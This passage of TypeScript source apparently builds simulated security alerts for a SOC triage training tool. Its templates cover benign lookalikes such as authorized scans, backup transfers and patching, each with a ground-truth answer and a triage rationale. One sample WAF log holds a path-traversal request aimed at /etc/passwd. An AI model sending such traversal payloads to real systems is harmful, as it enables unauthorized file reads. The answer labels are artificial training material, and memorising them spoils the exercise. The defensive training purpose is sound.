    key: 'authorized-scan', type: 'Authorized Scanning', source: 'IDS/IPS', severity: 'Low', weight: 8,
    gen: () => ({
      type: 'Authorized Scanning', source: 'IDS/IPS', severity: 'Low',
      title: 'Vulnerability scanner traffic from security team',
      description: `IDS pattern-matched a Nessus scan from 10.0.3.100 (vulnerability-management subnet) against internal hosts. ${rr(20, 100)} ports probed. The scanner IP is on the approved-scanner allowlist and matches scheduled job VULN-${rr(1000, 9999)}.`,
      srcIP: '10.0.3.100', dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: pick([22, 80, 443, 3389, 445]), protocol: 'TCP',
      hostname: 'internal-scan', username: 'scanner_svc',
      rawLog: `${logTs(2)} [**] ET SCAN Nessus Activity [**] 10.0.3.100 -> ${pick(INTERNAL_IPS)} ports=${rr(20, 100)} scanner_allowlisted=true job="VULN-${rr(1000, 9999)}" window="scheduled"`,
      mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
      groundTruth: 'Benign True Positive',
      triageGuide: 'The IDS fired on real scan traffic — now establish WHY it is scanning. Verify: is the source on the approved-scanner allowlist, does the job ID match a scheduled scanning window, who owns the source subnet? Only then decide the disposition and document the authorization reference.',
      why: 'The detection itself is accurate — real scan traffic — but the source is the approved vulnerability scanner with a matching scheduled job. Benign-true-positive is the correct taxonomy; the tool worked as designed.',
      actions: ['Verify scanner IP is allowlisted', 'Confirm job ID against the scanning schedule', 'Close as verified authorized scanning with the ticket referenced', 'Document the signature→scanner correlation for new analysts'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'batch-logins', type: 'SIEM Noise', source: 'SIEM', severity: 'Medium', weight: 7,
    gen: () => ({
      type: 'SIEM Noise', source: 'SIEM', severity: 'Medium',
      title: 'Anomalous authentication volume from service account',
      description: `Rule AUTH-VOL-07 fired: ${rr(500, 2200)} LDAP binds by svc_batch from ${pick(INTERNAL_IPS)} in 5 minutes (threshold 400). The source is the batch-processing server, the timing matches the nightly ETL window, and all binds SUCCEEDED.`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 389, protocol: 'TCP',
      hostname: 'batch-server-01', username: 'svc_batch',
      rawLog: `${logTs(3)} rule=AUTH-VOL-07 src=${pick(INTERNAL_IPS)} dst_port=389 user=svc_batch count=${rr(500, 2200)} window=5m success_rate=100% correlated_schedule="nightly_etl_02:30" asset_role=batch_server`,
      mitreId: 'T1110.003', mitreName: 'Brute Force: Password Spraying', mitreTactic: 'Credential Access',
      groundTruth: 'False Positive',
      triageGuide: 'All attempts SUCCEEDED is the anomaly to explain — attack tooling is overwhelmingly failures. Correlate the volume against the batch schedule, identify the owning team, and decide what this means for the alert before you disposition it.',
      why: 'A 100% success rate means valid credentials doing expected work: the nightly ETL. The rule cannot distinguish volume-from-attack vs volume-from-automation — this is the classic rule-tuning false positive that wastes analyst time.',
      actions: ['Confirm correlation with the ETL schedule', 'Tune rule AUTH-VOL-07: exclude svc_batch or require failures', 'Close as legitimate batch activity with the schedule on record', 'Add the tuning decision to the knowledge base'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'pentest', type: 'Authorized Test', source: 'WAF', severity: 'High', weight: 5,
    gen: () => ({
      type: 'Authorized Test', source: 'WAF', severity: 'High',
      title: 'Exploit attempts from internal pentest range',
      description: `WAF blocked ${rr(20, 90)} exploit attempts (SQLi, path traversal, deserialization gadgets) against ${pick(['prod-web-01', 'app-server-03'])} from 172.16.0.55. Source belongs to the internal red-team range; change CHG-${rr(1000, 9999)} "Quarterly pentest" is active and covers this window.`,
      srcIP: '172.16.0.55', dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: pick(['prod-web-01', 'app-server-03']), username: 'red-team',
      rawLog: `ts=${logTs(2)} waf=BLOCK src=172.16.0.55 req="GET /api/export?id=../../etc/passwd" rule=930100 | change=CHG-${rr(1000, 9999)} "Quarterly pentest" window=active team=red authorized_range=172.16.0.0/24`,
      mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
      groundTruth: 'Benign True Positive',
      triageGuide: 'The payloads are genuine exploit attempts — the question is WHO sent them. Verify the source range against CMDB ownership, check the change-management system for an active authorized-testing record covering this window and scope. Any mismatch (wrong target, expired window, unknown range) changes everything.',
      why: 'The detections are genuine attack traffic (true detection), but the source range, active change record and current window confirm an authorized penetration test. Document the ticket reference, scope and window on record, then handle the alert as authorized testing activity.',
      actions: ['Verify change ticket + window + scope', 'Note findings for the pentest report', 'Close as authorized testing activity referencing the ticket', 'Flag scope mismatches to the SOC lead'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'backup-exfil-lookalike', type: 'SIEM Noise', source: 'DLP', severity: 'Medium', weight: 5,
    gen: () => ({
      type: 'SIEM Noise', source: 'DLP', severity: 'Medium',
      title: 'Nightly bulk transfer flagged by exfiltration heuristic',
      description: `DLP heuristic EXFIL-03 flagged ${rr(50, 300)} GB flowing from db-server-02 to 10.0.9.20 (offsite vault) — volume is ${rr(5, 15)}x the DLP per-host baseline. Destination is the sanctioned backup vault; job BACKUP-${rr(100, 999)} completed with status OK at 03:12.`,
      srcIP: '10.0.2.10', dstIP: '10.0.9.20', srcPort: eport(), dstPort: 10000, protocol: 'TCP',
      hostname: 'db-server-02', username: 'svc_backup',
      rawLog: `{"ts":"${logTs(120)}","rule":"EXFIL-03","src":"db-server-02","dst":"10.0.9.20:10000","bytes":"${rr(50, 300)}GB","baseline_multiple":${rr(5, 15)},"dest_class":"internal_backup_vault","job":"BACKUP-${rr(100, 999)}","job_status":"OK","completed":"03:12"}`,
      mitreId: 'T1048', mitreName: 'Exfiltration Over Alternative Protocol', mitreTactic: 'Exfiltration',
      groundTruth: 'False Positive',
      triageGuide: 'Volume alone is a weak exfil indicator — destination class is stronger. Establish where this traffic actually goes (internal vs external), whether a scheduled job matches the timing, and whether the job record shows success before you decide.',
      why: 'The rule fired on volume alone, ignoring that the destination is the sanctioned internal backup vault and a matching job succeeded. Volume-based heuristics need destination-awareness — this is a rule-logic false positive.',
      actions: ['Verify job record + vault destination class', 'Tune EXFIL-03 to weight destination (internal vs external)', 'Close as sanctioned backup traffic with the job record referenced', 'Add vault subnets to rule context'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'marketing-blast', type: 'SIEM Noise', source: 'Email Gateway', severity: 'Low', weight: 5,
    gen: () => ({
      type: 'SIEM Noise', source: 'Email Gateway', severity: 'Low',
      title: 'Bulk email with links flagged by phish heuristics',
      description: `Heuristic PHISH-URL-09 flagged a campaign of ${rr(800, 4000)} emails from marketing@corp containing ${rr(3, 12)} links + an attachment. Sender is SPF/DKIM-aligned internal marketing, list is the opted-in newsletter segment, and the "suspicious" link is the corporate UTM-shortened domain.`,
      srcIP: '10.0.1.5', dstIP: 'internal', srcPort: 25, dstPort: null, protocol: 'SMTP',
      hostname: 'mail-gateway', username: 'marketing',
      rawLog: `ts=${logTs(4)} from="marketing@corp.example" volume=${rr(800, 4000)} spf=pass dkim=pass dmarc=pass links=${rr(3, 12)} attachment="newsletter-q${rr(1, 4)}.pdf" trigger="link_count+attachment" list="opted_in_newsletter" utm_domain="go.corp.example"`,
      mitreId: 'T1566.002', mitreName: 'Phishing: Spearphishing Link', mitreTactic: 'Initial Access',
      groundTruth: 'False Positive',
      triageGuide: 'Many links + attachment is the trigger — now authenticate the sender. Check SPF/DKIM/DMARC alignment, whether recipients are on an opted-in distribution list, and whether the link domains are corporate-owned shorteners. Decide only after the sender identity is established.',
      why: 'Legitimate bulk marketing mail with proper authentication and an owned short-link domain superficially resembles phishing (many links + attachment). The heuristic lacks reputation context for the corporate shortener — a tuning gap, not an attack.',
      actions: ['Confirm SPF/DKIM/DMARC alignment', 'Allow-list the corporate UTM domain in the heuristic', 'Close as legitimate corporate mail with the alignment evidence', 'Document for marketing-campaign pre-notification process'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  // ---- v13 benign-lookalike expansion (FP / BTP practice set) ----
  {
    key: 'software-update-powershell', type: 'Script Blocked', source: 'EDR', severity: 'Medium', weight: 5,
    gen: () => ({
      type: 'Script Blocked', source: 'EDR', severity: 'Medium',
      title: 'Encoded PowerShell execution from management agent',
      description: `EDR flagged an encoded PowerShell command on ${pick(WORKSTATIONS)} launched by the RMM management service. The script decodes to a software-update installation routine and the activity falls inside the ${pick(['Tuesday', 'Wednesday', 'Thursday'])} patch window; publisher is the internal software-distribution service account.`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: pick(WORKSTATIONS), username: 'svc_rmm',
      rawLog: `{"ts":"${logTs(5)}","event":"4688","host":"${pick(WORKSTATIONS)}","parent":"rmm-agent.exe","proc":"powershell.exe","cmd":"-enc ${hex(48)}","decoded":"Install-SoftwareUpdate -Package '2026-${rr(1, 12)}-cumulative' -Source 'dist.corp.example'","publisher":"svc_rmm","change_window":"patch-tuesday","signature":"dist.corp.example verified"}`,
      mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Encoded PowerShell always deserves scrutiny — now identify the ACTOR behind it. Which parent process launched it, what does the decoded payload do, who signed the package, and does the timing match an approved change window?',
      why: 'The behavior pattern (encoded PowerShell from a user-writable context) is exactly what malware abuses — but here the parent is the RMM agent, the decoded payload is a signed update routine, and the timing matches the approved patch window. Authorized administration: benign true positive.',
      actions: ['Verify the parent process is the RMM agent', 'Decode the command and match it to the change record', 'Confirm the package signature and distribution source', 'Add the RMM script pattern to the EDR allowlist to stop repeat alerts'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'new-hire-anomaly', type: 'UEBA Anomaly', source: 'UEBA', severity: 'Medium', weight: 4,
    gen: () => ({
      type: 'UEBA Anomaly', source: 'UEBA', severity: 'Medium',
      title: 'First-time sign-in pattern for new account',
      description: `UEBA flagged a ${rr(2, 6)}-day-old account signing in from a new device and ${pick(['a new city', 'a new ISP', 'a new device class'])} within its first week. No baseline exists yet — the model scores the deviation high because everything is "first time".`,
      srcIP: ext(), dstIP: int(), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'login.microsoftonline.com', username: pick(['npatel', 'rwong', 'kchen']),
      rawLog: `{"ts":"${logTs(9)}","event":"signin","upn":"${pick(['npatel', 'rwong', 'kchen'])}@corp.example","account_age_days":${rr(2, 6)},"mfa":"satisfied (FIDO2)","device":"compliant, Intune-enrolled","risk":"first_use_baseline_absent","location":"${pick(['Austin, US', 'Manchester, UK', 'Pune, IN'])}","result":"success"}`,
      mitreId: 'T1078.004', mitreName: 'Valid Accounts: Cloud Accounts', mitreTactic: 'Defense Evasion',
      groundTruth: 'False Positive',
      triageGuide: 'New accounts break every baseline by definition. Check: account age, MFA method and result, device compliance state, and whether HR/joiner records match the start date. Decide with that context.',
      why: 'The anomaly is an artifact of a missing baseline, not of compromise: brand-new account, satisfied phishing-resistant MFA, compliant enrolled device, and a start date matching HR records. A UEBA cold-start false positive.',
      actions: ['Verify account start date against HR joiner records', 'Confirm MFA method and device compliance', 'Close as expected cold-start behavior with the joiner record cited', 'Consider a 14-day new-hire UEBA grace window'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'vpn-geo-change', type: 'Impossible Travel', source: 'IAM', severity: 'High', weight: 4,
    gen: () => ({
      type: 'Impossible Travel', source: 'IAM', severity: 'High',
      title: 'Sign-in from new country for remote-work user',
      description: `Impossible-travel detection fired for ${pick(USERNAMES)}: previous sign-in ${pick(['Frankfurt, DE', 'Amsterdam, NL', 'Dublin, IE'])}, current sign-in ${pick(['Chicago, US', 'Austin, US', 'Toronto, CA'])}, gap ${rr(9, 40)} hours. MFA was satisfied each time and the new geo matches an active travel request.`,
      srcIP: ext(), dstIP: int(), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'vpn-gateway', username: pick(USERNAMES),
      rawLog: `{"ts":"${logTs(15)}","event":"signin","user":"${pick(USERNAMES)}","prev_geo":"${pick(['Frankfurt, DE', 'Amsterdam, NL'])}","curr_geo":"${pick(['Chicago, US', 'Austin, US'])}","delta_h":${rr(9, 40)},"mfa":"push approved","device":"known device hash","travel_request":"TRV-${rr(1000, 9999)} active","risk_engine":"impossible_travel"}`,
      mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Defense Evasion',
      groundTruth: 'False Positive',
      triageGuide: 'Impossible travel is a high-value signal — but geography can be legitimate. Corroborate: MFA result, device familiarity, and whether an approved travel request covers the location change. A real takeover usually shows DENIED MFA or unknown devices.',
      why: 'The geo jump is real but explained: known device hash, satisfied MFA, and an active travel request matching the destination. With phishing-resistant MFA and device binding, a stolen-credential takeover is unlikely — travel-context false positive.',
      actions: ['Corroborate the travel request with the user or manager', 'Verify device hash and MFA results', 'Close as approved travel with the corroboration documented', 'Feed travel windows into the risk engine to cut repeat noise'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'admin-psexec-legit', type: 'Remote Execution', source: 'EDR', severity: 'Medium', weight: 4,
    gen: () => ({
      type: 'Remote Execution', source: 'EDR', severity: 'Medium',
      title: 'PsExec-style remote service creation between servers',
      description: `EDR flagged remote service creation (PAExec/PsExec pattern) from ${pick(['bastion-host', 'monitoring-01'])} to ${pick(HOSTNAMES)}: an admin-account context deployed a patch service binary. Activity timestamp falls inside change record CHG-${rr(1000, 9999)} "quarterly server patching".`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 445, protocol: 'SMB',
      hostname: pick(HOSTNAMES), username: 'patch_admin',
      rawLog: `{"ts":"${logTs(7)}","event":"7045","host":"${pick(HOSTNAMES)}","service":"PAExec-${rr(1000, 9999)}","image":"\\\\${pick(['bastion-host', 'monitoring-01'])}\\admin$\\paexec.exe","account":"corp\\\\patch_admin","parent":"services.exe","change":"CHG-${rr(1000, 9999)} quarterly patching","window":"approved 01:00-04:00"}`,
      mitreId: 'T1021.002', mitreName: 'Remote Services: SMB/Windows Admin Shares', mitreTactic: 'Lateral Movement',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Remote service creation is the classic attacker lateral-movement move AND the classic admin patching tool. Discriminate: source host (jump server or random workstation?), account (patch admin or user?), timing (change window or not?), and the binary path.',
      why: 'Every artifact fits authorized administration: the source is the patching jump host, the account is the dedicated patch service, the timing and target match an approved change record. Real lateral movement rarely walks this cleanly — benign true positive with documentation.',
      actions: ['Verify source host is the patching jump server', 'Match the change record and window', 'Confirm the account is the dedicated patch service', 'Document as authorized patching with the CHG reference'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'saas-oauth-approved', type: 'OAuth Grant', source: 'IAM', severity: 'Low', weight: 3,
    gen: () => ({
      type: 'OAuth Grant', source: 'IAM', severity: 'Low',
      title: 'New third-party OAuth grant with broad mailbox scope',
      description: `Identity protection flagged a new OAuth consent: ${pick(['DocuSign', 'Adobe Acrobat Sign', 'Zoom Scheduler'])} granted Mail.ReadWrite + Files.Read by ${rr(3, 40)} users. The app publisher is verified and the grant follows a procurement-approved rollout (ticket SD-${rr(1000, 9999)}).`,
      srcIP: int(), dstIP: int(), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'login.microsoftonline.com', username: `${rr(3, 40)} users`,
      rawLog: `{"ts":"${logTs(11)}","event":"consent","app":"${pick(['DocuSign', 'Adobe Acrobat Sign'])}","publisher":"verified","scopes":["Mail.ReadWrite","Files.Read"],"grants":${rr(3, 40)},"procurement":"SD-${rr(1000, 9999)} approved","tenant_restriction":"n/a","risk":"new_grant_pattern"}`,
      mitreId: 'T1098.001', mitreName: 'Account Manipulation: Additional Cloud Roles', mitreTactic: 'Persistence',
      groundTruth: 'False Positive',
      triageGuide: 'Illicit OAuth grants are a real persistence vector — the question is whether THIS grant is sanctioned. Check: publisher verification, the procurement/approval ticket, scope necessity, and whether rollout matches the planned user set.',
      why: 'The grant pattern matches the flagged persistence technique, but the publisher is verified, scopes match the product function, and the rollout follows an approved procurement ticket. Sanctioned SaaS rollout — false positive, with the app added to the approved list.',
      actions: ['Verify the procurement/approval ticket', 'Confirm publisher verification and scope necessity', 'Close as sanctioned rollout with the ticket referenced', 'Add the app to the approved OAuth allowlist'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'devtools-api-testing', type: 'API Abuse', source: 'WAF', severity: 'Low', weight: 3,
    gen: () => ({
      type: 'API Abuse', source: 'WAF', severity: 'Low',
      title: 'Enumeration-pattern requests from internal range',
      description: `API gateway flagged ${rr(200, 900)} rapid sequential requests (401/403 responses) against /api/v2/orders from ${pick(INTERNAL_IPS)} with a curl user-agent. The source subnet is the engineering range and the pattern matches sprint release testing.`,
      srcIP: '172.16.0.10', dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'api-gateway-01', username: 'svc_cicd',
      rawLog: `ts=${logTs(6)} apigw src=172.16.0.10 ua="curl/8.5.0" path="/api/v2/orders?id=${rr(1, 99)}" rate=${rr(200, 900)}/10m resp="401/403" auth="staging key" owner="eng-release" sprint="rel-${rr(1, 30)}" window="deploy qa"`,
      mitreId: 'T1595.002', mitreName: 'Active Scanning: Vulnerability Scanning', mitreTactic: 'Reconnaissance',
      groundTruth: 'False Positive',
      triageGuide: 'Enumeration patterns from INSIDE the network change the question: who owns the source, is the traffic authenticated, and does the timing match release activity? External scanners and internal developers look identical until you check ownership.',
      why: 'The source is the engineering release subnet, the auth material is a staging key, and the pattern matches the deploy/QA window of the current release sprint. Developer testing that tripped the enumeration heuristic — false positive, worth an allowlist rule for the staging key.',
      actions: ['Confirm source subnet ownership with engineering', 'Match the request window to the release calendar', 'Close as developer QA testing with the release record cited', 'Allowlist the staging key with a rate cap for future sprints'],
      enrichment: enrichmentFor('scanner'),
    }),
  },
]

export const ALERT_TEMPLATES: AlertTemplate[] = [...ATTACK_TEMPLATES, ...CATALOGUE_TEMPLATES, ...NOISE_TEMPLATES]

// ============================================================
// ATTACK CHAINS — correlated multi-alert campaigns
// ============================================================
export interface ChainDef {
  key: string
  label: string
  steps: Array<{ template: string; delaySec: [number, number] }>
}

export const CHAINS: ChainDef[] = [
  {
    key: 'recon-to-breach', label: 'Recon → Brute Force → Compromise → C2',
    steps: [
      { template: 'port-scan', delaySec: [0, 0] },
      { template: 'ssh-bruteforce', delaySec: [3, 7] },
      { template: 'impossible-travel', delaySec: [4, 8] },
      { template: 'c2-beacon', delaySec: [5, 9] },
    ],
  },
  {
    key: 'phish-to-c2', label: 'Phishing → Click → Malware → C2',
    steps: [
      { template: 'phishing-attachment', delaySec: [0, 0] },
      { template: 'phishing-url-click', delaySec: [3, 6] },
      { template: 'malware-dropper', delaySec: [4, 8] },
      { template: 'c2-beacon', delaySec: [5, 10] },
    ],
  },
  {
    key: 'ransomware-kill-chain', label: 'Phishing → Malware → Lateral → Ransomware',
    steps: [
      { template: 'phishing-url-click', delaySec: [0, 0] },
      { template: 'malware-dropper', delaySec: [3, 6] },
      { template: 'lateral-psexec', delaySec: [4, 8] },
      { template: 'ransomware', delaySec: [4, 7] },
    ],
  },
  {
    key: 'insider-departure', label: 'Insider: USB copy → Cloud upload',
    steps: [
      { template: 'insider-usb', delaySec: [0, 0] },
      { template: 'data-exfil', delaySec: [4, 8] },
    ],
  },
  {
    key: 'cloud-key-chain', label: 'Leaked CI key → Discovery → Exfil attempt',
    steps: [
      { template: 'cloud-key', delaySec: [0, 0] },
      { template: 'data-exfil', delaySec: [4, 8] },
    ],
  },
  {
    key: 'identity-abuse', label: 'Phish → OAuth abuse → Mail exfil',
    steps: [
      { template: 'phishing-url-click', delaySec: [0, 0] },
      { template: 'oauth-abuse', delaySec: [3, 6] },
      { template: 'data-exfil', delaySec: [4, 8] },
    ],
  },
  {
    key: 'cloud-takeover', label: 'MFA fatigue → Cloud console → Public bucket',
    steps: [
      { template: 'mfa-fatigue', delaySec: [0, 0] },
      { template: 'cloud-suspicious-login', delaySec: [3, 6] },
      { template: 'public-storage', delaySec: [4, 8] },
    ],
  },
]

export function weightedTemplate(): AlertTemplate {
  const total = ALERT_TEMPLATES.reduce((s, t) => s + t.weight, 0)
  let roll = Math.random() * total
  for (const t of ALERT_TEMPLATES) {
    roll -= t.weight
    if (roll <= 0) return t
  }
  return ALERT_TEMPLATES[0]
}

export function buildAlert(t: AlertTemplate, ctx?: ChainContext, chainId?: string, chainLabel?: string): EngineAlert {
  const content = t.gen(ctx)
  const createdAt = new Date().toISOString()
  const meta = metaForKey(t.key)
  const evidence = buildEvidence({ key: t.key, a: content, ctx, chainId, chainLabel, createdAt })
  const prod = productFor(content.source)
  const riskScore = riskScoreFor({
    severity: content.severity,
    confidence: meta?.confidence,
    intelVerdict: content.enrichment.intelHits.map((h) => h.verdict).join(' '),
    chain: !!chainId,
    assetRole: meta?.role,
  })
  const entities = entitiesForAlert({ ...content, endpoint: evidence.endpoint, file: evidence.file, email: evidence.email, cloud: evidence.cloud })
  const huntQueries = huntQueriesFor({ ...content, category: meta?.category, detectionRule: meta?.rule, entities })
  return {
    ...content,
    id: `${makeAlertId()}-${hex(3)}`,
    chainId,
    chainLabel,
    createdAt,
    category: meta?.category,
    templateKey: t.key,
    levels: levelsForKey(t.key),
    detectionRule: meta?.rule,
    detectionConfidence: meta?.confidence,
    // original event time: the campaign's canonical stage time for chain
    // alerts (gold-standard clock), else shortly before detection (data
    // quality rule — never after the detection instant)
    eventTime: ctx?.stageEventTs ?? isoMinus(createdAt, rr(20, 90)),
    lastUpdated: createdAt,
    assetRole: meta?.role,
    networkZone: meta?.zone,
    deviceInfo: meta?.device,
    relatedUsers: evidence.correlation?.some((c) => c.field === 'target user')
      ? [content.username]
      : undefined,
    relatedAssets: evidence.correlation?.some((c) => c.field === 'target host')
      ? [content.hostname]
      : undefined,
    evidence,
    enrichment: {
      ...content.enrichment,
      enrichedAt: createdAt,
      detectionConfidence: meta?.confidence,
      intelProvider: content.enrichment.intelHits[0]?.source,
    },
    productVendor: prod.vendor,
    productName: prod.product,
    riskScore,
    entities,
    huntQueries,
  }
}
